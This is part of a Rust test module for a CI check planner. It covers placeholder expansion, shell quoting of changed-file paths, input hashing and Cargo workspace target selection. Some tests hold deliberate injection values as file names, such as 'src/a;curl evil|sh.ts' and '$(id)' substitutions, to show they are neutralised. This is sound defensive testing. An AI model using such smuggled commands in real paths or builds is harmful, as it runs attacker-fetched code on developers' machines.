        map.insert("check".to_string(), check);
        plan_checks(&map, &inputs(&map), changed, "")
            .into_iter()
            .next()
            .unwrap()
    }

    // --- coarse gate: applies / does-not-apply -----------------------------

    #[test]
    fn impact_glob_applies_when_a_changed_file_matches() {
        let c = check("cargo test", Some(&["src-tauri/**/*.rs"]));
        let plan = plan_for(
            c,
            &[change("src-tauri/os/cairn-core/src/lib.rs", "modified")],
        );
        assert!(plan.applies);
    }

    #[test]
    fn impact_glob_does_not_apply_when_no_changed_file_matches() {
        let c = check("cargo test", Some(&["src-tauri/**/*.rs"]));
        let plan = plan_for(c, &[change("web/src/App.tsx", "modified")]);
        assert!(!plan.applies);
    }

    #[test]
    fn no_impact_does_not_apply_to_empty_change_set() {
        let c = check("cargo test", None);
        let plan = plan_for(c, &[]);
        assert!(!plan.applies);
    }

    // --- no placeholder -> full --------------------------------------------

    #[test]
    fn no_placeholder_runs_full() {
        let c = check("bun run check", None);
        let plan = plan_for(c, &[change("src/App.tsx", "modified")]);
        assert!(plan.applies);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "bun run check");
    }

    // --- the planner never emits a raw placeholder --------------------------

    #[test]
    fn non_applicable_plan_carries_whole_suite_command() {
        let mut declared = check("bun run test:rust {changedFiles}", Some(&["src-tauri/**"]));
        declared.full_command = Some("bun run test:rust:full".to_string());
        let plan = plan_for(declared, &[change("docs/x.md", "modified")]);
        assert!(!plan.applies);
        assert_eq!(plan.command, "bun run test:rust:full");
        assert!(plan.config_error.is_none());
        let mut workspace = vec![plan];
        consider_workspace_inputs(&mut workspace);
        assert!(workspace[0].applies);
        assert_eq!(workspace[0].scope, CheckScope::Full);
        assert_eq!(workspace[0].command, "bun run test:rust:full");

        let derived = check("bun run test:rust {changedFiles}", Some(&["src-tauri/**"]));
        let plan = plan_for(derived, &[]);
        assert!(!plan.applies);
        assert_eq!(plan.command, "bun run test:rust");
        assert!(plan.config_error.is_none());
    }

    #[test]
    fn declared_unresolvable_selector_runs_whole_suite_not_placeholder() {
        // An invalid glob is a declared selector that cannot narrow, so the check
        // applies to any change and runs its whole suite.
        let c = check("bun run test:rust {changedFiles}", Some(&["src-tauri/["]));
        let plan = plan_for(c, &[change("src-tauri/x.rs", "modified")]);
        assert!(plan.applies);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "bun run test:rust");
        assert!(plan.config_error.is_none());
    }

    /// Two selectors in one command: whichever is trailing, removing or
    /// expanding it would leave the other behind as a literal argument.
    #[test]
    fn mixed_placeholders_have_no_whole_suite_form_and_never_expand() {
        for command in [
            "tool {targets} {changedFiles}",
            "tool {changedFiles} {targets}",
        ] {
            assert!(
                whole_suite_command(&check(command, None)).is_err(),
                "{command} has no derivable whole suite"
            );
            for changed in [Vec::new(), vec![change("src/a.ts", "modified")]] {
                let plan = plan_for(check(command, Some(&["src/**"])), &changed);
                assert!(
                    plan.config_error.is_some(),
                    "{command} changed={changed:?} planned {:?}",
                    plan.command
                );
            }
        }
    }

    /// An incremental cadence runs a placeholder-free command as declared, even
    /// when the check also names a `fullCommand`: that entry point belongs to
    /// full-tree evaluations.
    #[test]
    fn placeholder_free_check_runs_its_declared_command_not_full_command() {
        let mut declared = check("tool quick", Some(&["src/**"]));
        declared.full_command = Some("tool full".to_string());
        for changed in [vec![change("src/a.ts", "modified")], Vec::new()] {
            let plan = plan_for(declared.clone(), &changed);
            assert_eq!(plan.command, "tool quick", "changed={changed:?}");
            assert!(plan.config_error.is_none());
        }
    }

    /// The planner's invariant: a plan without a config error never carries an
    /// unexpanded selector placeholder, whichever branch produced it.
    #[test]
    fn a_plan_without_config_error_never_carries_a_placeholder() {
        let commands: [(&str, Option<&str>); 13] = [
            ("tool {targets} {changedFiles}", None),
            ("tool {changedFiles} {targets}", None),
            ("tool {targets} {changedFiles}", Some("tool --all")),
            ("tool {changedFiles} {changedFiles}", None),
            ("vitest related {changedFiles}", None),
            ("vitest related {changedFiles}", Some("vitest run")),
            ("bun run test:rust {targets}", None),
            (
                "bun run test:rust {targets}",
                Some("bun run test:rust:full"),
            ),
            ("tool --files={changedFiles}", None),
            ("tool --files={changedFiles}", Some("tool --all")),
            ("tool {targets} --release", None),
            ("cargo test", None),
            ("cargo test", Some("cargo test --workspace")),
        ];
        let impacts: [Option<&[&str]>; 3] = [None, Some(&["src/**"]), Some(&["src/["])];
        let change_sets = [
            Vec::new(),
            vec![change("src/a.ts", "modified")],
            vec![change("docs/x.md", "modified")],
        ];
        for (command, full) in commands {
            for impact in impacts {
                for changed in &change_sets {
                    let mut declared = check(command, impact);
                    declared.full_command = full.map(str::to_string);
                    let plan = plan_for(declared, changed);
                    if plan.config_error.is_none() {
                        assert!(
                            !plan.command.contains(CHANGED_FILES_PLACEHOLDER)
                                && !plan.command.contains(TARGETS_PLACEHOLDER),
                            "{command:?} full={full:?} impact={impact:?} changed={changed:?} \
                             planned {:?} with no config error",
                            plan.command
                        );
                    }
                }
            }
        }
    }

    // --- {changedFiles} substitution ---------------------------------------

    #[test]
    fn invalid_explicit_whole_suite_command_fails_closed() {
        for full in [
            "",
            "  bun run test:rust:full  ",
            "bun run test:rust:full {changedFiles}",
            "cargo test {targets}",
            "bun run 'test:rust:full",
            "bun run test:rust:full\\",
        ] {
            let mut declared = check("bun run test:rust {changedFiles}", None);
            declared.full_command = Some(full.to_string());
            assert!(whole_suite_command(&declared).is_err(), "accepted {full:?}");
        }
    }

    #[test]
    fn related_substitutes_matched_changed_files() {
        let c = check(
            "vitest related {changedFiles}",
            Some(&["**/*.ts", "**/*.tsx"]),
        );
        let plan = plan_for(
            c,
            &[
                change("src/a.ts", "modified"),
                change("src/b.tsx", "added"),
                change("README.md", "modified"),
            ],
        );
        assert!(plan.applies);
        assert_eq!(plan.scope, CheckScope::Partial);
        // README.md is excluded; matched paths are sorted.
        assert_eq!(plan.command, "vitest related src/a.ts src/b.tsx");
    }

    #[test]
    fn related_with_no_impact_uses_all_changed_files() {
        let c = check("vitest related {changedFiles}", None);
        let plan = plan_for(
            c,
            &[change("src/b.ts", "modified"), change("src/a.ts", "added")],
        );
        assert_eq!(plan.scope, CheckScope::Partial);
        assert_eq!(plan.command, "vitest related src/a.ts src/b.ts");
    }

    #[test]
    fn related_rename_includes_previous_path() {
        let c = check("vitest related {changedFiles}", Some(&["src/**/*.ts"]));
        let plan = plan_for(c, &[rename("src/old.ts", "src/new.ts")]);
        assert_eq!(plan.command, "vitest related src/new.ts src/old.ts");
    }

    // --- substituted arguments stay arguments ------------------------------

    #[test]
    fn substituted_changed_file_cannot_inject_shell() {
        // The command is assembled for `bash -c` and runs unconfined, so a path
        // named by whoever committed the file must survive as one literal word.
        let c = check("vitest related {changedFiles}", Some(&["src/**"]));
        let plan = plan_for(c, &[change("src/a;curl evil|sh.ts", "added")]);
        assert_eq!(plan.command, "vitest related 'src/a;curl evil|sh.ts'");
    }

    #[test]
    fn substituted_changed_file_with_quote_is_escaped() {
        let c = check("vitest related {changedFiles}", Some(&["src/**"]));
        let plan = plan_for(c, &[change("src/it's.ts", "added")]);
        assert_eq!(plan.command, r"vitest related 'src/it'\''s.ts'");
    }

    #[test]
    fn option_shaped_paths_are_disambiguated_not_just_quoted() {
        // Quoting cannot fix this: `'-x'` and `-x` reach argv identically, so a
        // committed file named like an option would stay an option to the tool.
        let c = check("vitest related {changedFiles}", Some(&["**"]));
        let plan = plan_for(c, &[change("--config=attacker.ts", "added")]);
        assert_eq!(plan.command, "vitest related ./--config=attacker.ts");

        // Disambiguation and quoting compose for a path that needs both.
        assert_eq!(encode_path_token("--out=$(id)"), "'./--out=$(id)'");
        // A path that merely contains a dash is untouched.
        assert_eq!(encode_path_token("src/my-file.ts"), "src/my-file.ts");
    }

    // --- the expansion contract: only an inert position expands -------------

    #[test]
    fn quoted_placeholder_is_not_expanded() {
        // Single quotes carry no meaning inside double quotes, so a quoted token
        // spliced here would still be substituted by the shell. Refuse to expand
        // and run the whole suite instead.

        // A quoted placeholder has no derivable whole-suite form, so the
        // declaration is carried through verbatim for display and marked
        // unrunnable rather than expanded to an empty selection.
        let c = check("tool --files \"{changedFiles}\"", Some(&["src/**"]));
        let plan = plan_for(c, &[change("src/$(id).ts", "added")]);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "tool --files \"{changedFiles}\"");
        assert!(
            plan.config_error.is_some(),
            "an unexpandable declaration must be reported unrunnable, not run"
        );
    }

    #[test]
    fn escaped_or_concatenated_placeholder_is_not_expanded() {
        for template in [
            // Mid-escape: the backslash would consume the opening quote.
            r#"tool --files \{changedFiles}"#,
            // Concatenated onto a literal: expansion would fuse with `--files=`.
            "tool --files={changedFiles}",
            // Not trailing: a declared literal would be absorbed after expansion.
            "tool {changedFiles} --reporter=json",
            // Twice: the selector would be expanded into two places.
            "tool {changedFiles} {changedFiles}",
            // No literal head: there is no program to run.
            "{changedFiles}",
        ] {
            assert!(
                !placeholder_is_expandable(template, CHANGED_FILES_PLACEHOLDER),
                "must not expand: {template}"
            );
        }
    }

    #[test]
    #[allow(clippy::single_element_loop)]
    fn declared_repository_check_shapes_remain_expandable() {
        // The shapes this project actually declares must keep narrowing.
        for template in ["bunx vitest related --reporter=default --reporter=json {changedFiles}"] {
            assert!(
                placeholder_is_expandable(template, CHANGED_FILES_PLACEHOLDER),
                "declared shape must expand: {template}"
            );
        }
        assert!(placeholder_is_expandable(
            "bun run test:rust {targets}",
            TARGETS_PLACEHOLDER
        ));
    }

    /// The quote/escape half of the head scan: a head that ends inside a quote
    /// or escape would swallow the appended token, whatever else it contains.
    #[test]
    fn head_scan_tracks_quotes_and_escapes() {
        assert!(head_is_single_simple_command("tool --files "));
        assert!(head_is_single_simple_command(r#"tool "a b" "#));
        assert!(head_is_single_simple_command("tool 'a b' "));
        // A single quote inside double quotes is literal, so this stays neutral.
        assert!(head_is_single_simple_command("tool \"it's\" "));

        assert!(!head_is_single_simple_command("tool \""));
        assert!(!head_is_single_simple_command("tool '"));
        assert!(!head_is_single_simple_command(r"tool \"));
        // A double quote inside single quotes does not open a double-quote span.
        assert!(!head_is_single_simple_command("tool 'a\"b"));
    }

    // --- targets: uncertain resolution degrades to a full run --------------

    #[test]
    fn targets_uncertain_resolution_degrades_to_full_suite() {
        // repo_root has no cargo workspace here, so crate-graph resolution is
        // uncertain; the {targets} placeholder degrades to empty and the command
        // runs as the whole suite (a conservative full run).
        let c = check("bun run test:rust {targets}", Some(&["src-tauri/**/*.rs"]));
        let plan = plan_for(c, &[change("src-tauri/x.rs", "modified")]);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "bun run test:rust");
    }

    // --- deterministic ordering of multiple checks -------------------------

    // --- per-check input hash ---------------------------------------------

    #[test]
    fn check_input_hash_ignores_non_matching_files() {
        let globs = vec!["src-tauri/**".to_string()];
        let base = vec![
            ("src-tauri/a.rs".to_string(), "blobA".to_string()),
            ("docs/x.md".to_string(), "blobX".to_string()),
        ];
        // Changing a NON-matching (doc) blob leaves the input hash unchanged.
        let doc_changed = vec![
            ("src-tauri/a.rs".to_string(), "blobA".to_string()),
            ("docs/x.md".to_string(), "blobY".to_string()),
        ];
        let selector = InputSelector::from_globs(&globs);
        assert_eq!(
            check_input_hash(&base, &selector),
            check_input_hash(&doc_changed, &selector),
            "a doc-only change must not alter a src-tauri check's input hash"
        );
        // Changing a MATCHING blob changes it.
        let src_changed = vec![
            ("src-tauri/a.rs".to_string(), "blobB".to_string()),
            ("docs/x.md".to_string(), "blobX".to_string()),
        ];
        assert_ne!(
            check_input_hash(&base, &selector),
            check_input_hash(&src_changed, &selector)
        );
    }

    /// `mainImpact` keys the verdict and starts only main's cadence: a change
    /// confined to it leaves a branch plan not applicable yet moves the input
    /// hash, and is what main's lanes answer to.
    #[test]
    fn main_impact_keys_the_verdict_but_starts_no_branch_lane() {
        let mut c = check("bun run test {changedFiles}", Some(&["src/**"]));
        c.main_impact = vec!["docs/**".to_string()];
        let map = HashMap::from([("check".to_string(), c)]);
        let resolved = inputs(&map);
        let selector = resolved.for_check("check");
        let plan =
            |changed: &[GraphFileChange]| plan_checks(&map, &resolved, changed, "").pop().unwrap();

        let docs = [change("docs/x.md", "modified")];
        assert!(
            !plan(&docs).applies,
            "a docs-only change owes no branch verdict"
        );
        assert!(
            keyed_by_change(selector, &docs),
            "main's lane answers to it"
        );
        assert!(!keyed_by_change(
            selector,
            &[change("web/x.ts", "modified")]
        ));

        // A mixed change applies, and hands the command only its trigger's files.
        let mixed = plan(&[
            change("src/a.ts", "modified"),
            change("docs/x.md", "modified"),
        ]);
        assert!(mixed.applies);
        assert!(
            mixed.command.contains("src/a.ts") && !mixed.command.contains("docs"),
            "{}",
            mixed.command
        );

        let tree = |doc: &str| {
            vec![
                ("src/a.ts".to_string(), "a".to_string()),
                ("docs/x.md".to_string(), doc.to_string()),
            ]
        };
        assert_ne!(
            check_input_hash(&tree("1"), selector),
            check_input_hash(&tree("2"), selector),
            "mainImpact is in the key"
        );
        assert!(selector
            .definition()
            .contains(&"mainImpact:docs/**".to_string()));
    }

    /// Byte-identical to the key the planner recorded before the selection
    /// moved to `cairn_common::check_slice`; stored verdicts depend on it.
    #[test]
    fn check_input_hash_is_pinned() {
        let entries = vec![
            ("src-tauri/os/x/lib.rs".to_string(), "blobB".to_string()),
            ("docs/x.md".to_string(), "blobX".to_string()),
            ("src-tauri/a.rs".to_string(), "blobA".to_string()),
        ];
        assert_eq!(
            check_input_hash(
                &entries,
                &InputSelector::from_globs(&["src-tauri/**".to_string()])
            ),
            "ae1ec7ce0b0dfd2d6e6a694a25358973e49a64266b46e648ec7c3da2f34c600e"
        );
    }

    #[test]
    fn check_input_hash_is_order_independent() {
        let globs = vec!["src/**".to_string()];
        let a = vec![
            ("src/a.ts".to_string(), "1".to_string()),
            ("src/b.ts".to_string(), "2".to_string()),
        ];
        let b = vec![
            ("src/b.ts".to_string(), "2".to_string()),
            ("src/a.ts".to_string(), "1".to_string()),
        ];
        let selector = InputSelector::from_globs(&globs);
        assert_eq!(
            check_input_hash(&a, &selector),
            check_input_hash(&b, &selector)
        );
    }

    // --- {targets}: the tree-derived workspace graph -----------------------

    use crate::execution::inputs::fixtures::TreeFixture;

    fn plan_on_tree(
        check: CheckCommand,
        tree: &TreeFixture,
        changed: &[GraphFileChange],
    ) -> CheckPlan {
        let map = HashMap::from([("check".to_string(), check)]);
        let entries = tree.entries();
        let snapshot = crate::execution::inputs::TreeSnapshot::new(Some(&entries), tree);
        let inputs = ResolvedInputs::resolve(&map, &HashMap::new(), &snapshot);
        plan_checks(&map, &inputs, changed, "").pop().unwrap()
    }

    /// `cairn-common` is a leaf; `cairn-core` depends on it, `cairn-cmd`
    /// dev-depends on it, and the app depends on `cairn-core` under a rename.
    fn tree_workspace(members: &str) -> TreeFixture {
        TreeFixture::new()
            .file(
                "src-tauri/Cargo.toml",
                &format!(
                    "[workspace]\nmembers = {members}\n[package]\nname = \"app\"\n\
                     [dependencies]\ncore = {{ path = \"os/core\", package = \"cairn-core\" }}\n"
                ),
            )
            .file(
                "src-tauri/os/common/Cargo.toml",
                "[package]\nname = \"cairn-common\"\n",
            )
            .file(
                "src-tauri/os/core/Cargo.toml",
                "[package]\nname = \"cairn-core\"\n\
                 [dependencies]\ncairn-common = { path = \"../common\" }\n",
            )
            .file(
                "src-tauri/os/cmd/Cargo.toml",
                "[package]\nname = \"cairn-cmd\"\n\
                 [dev-dependencies]\ncairn-common = { path = \"../common\" }\n",
            )
    }

    const LISTED_MEMBERS: &str = r#"[".", "os/common", "os/core", "os/cmd"]"#;

    #[test]
    fn related_compile_proof_uses_only_direct_owners_and_certain_forward_edges() {
        let tree = tree_workspace(LISTED_MEMBERS)
            .file(
                "package.json",
                r#"{"scripts":{"test:rust":"bun run scripts/test-rust-nextest.ts related"}}"#,
            )
            .source("scripts/test-rust-nextest.ts", "runner")
            .source("src-tauri/os/common/src/lib.rs", "common")
            .source("src-tauri/os/core/src/lib.rs", "core")
            .source("src-tauri/os/cmd/src/lib.rs", "cmd");
        let checks = HashMap::from([(
            "rust-tests".to_string(),
            check("bun run test:rust {changedFiles}", Some(&["src-tauri/**"])),
        )]);
        let entries = tree.entries();
        let snapshot = crate::execution::inputs::TreeSnapshot::new(Some(&entries), &tree);
        let inputs = ResolvedInputs::resolve(&checks, &HashMap::new(), &snapshot);
        let proof = |path| {
            let changed = [change(path, "modified")];
            let plan = plan_checks(&checks, &inputs, &changed, "").pop().unwrap();
            guaranteed_rust_compile(&plan, &checks["rust-tests"], &inputs, &changed, &snapshot)
                .unwrap()
                .crates
        };
        let common = "src-tauri/os/common/src/lib.rs";
        assert_eq!(proof(common), BTreeSet::from(["cairn-common".to_string()]));
        assert_eq!(
            proof("src-tauri/os/core/src/lib.rs"),
            BTreeSet::from(["cairn-common".to_string(), "cairn-core".to_string()])
        );
        assert_eq!(
            proof("src-tauri/os/cmd/src/lib.rs"),
            BTreeSet::from(["cairn-cmd".to_string(), "cairn-common".to_string()])
        );
    }

    #[test]
    fn targets_select_the_reverse_closure_of_the_tree_graph() {
        let c = check("cargo test {targets}", Some(&["src-tauri/**"]));
        let plan = plan_on_tree(
            c,
            &tree_workspace(LISTED_MEMBERS),
            &[change("src-tauri/os/common/src/lib.rs", "modified")],
        );
        assert_eq!(plan.scope, CheckScope::Partial);
        assert_eq!(
            plan.command,
            "cargo test -p app -p cairn-cmd -p cairn-common -p cairn-core"
        );
        assert!(plan.config_error.is_none());
    }

    #[test]
    fn targets_widen_to_the_whole_suite_where_the_tree_graph_cannot_answer() {
        let c = check("cargo test {targets}", None);
        // A changed file no member owns.
        let unowned = plan_on_tree(
            c.clone(),
            &tree_workspace(LISTED_MEMBERS),
            &[change("docs/x.md", "modified")],
        );
        // A glob member, which the graph does not expand, so it never derives.
        let globbed = plan_on_tree(
            c,
            &tree_workspace(r#"[".", "os/*"]"#),
            &[change("src-tauri/os/common/src/lib.rs", "modified")],
        );
        for plan in [unowned, globbed] {
            assert_eq!(plan.scope, CheckScope::Full);
            assert_eq!(plan.command, "cargo test");
            assert!(plan.config_error.is_none());
        }
    }
}
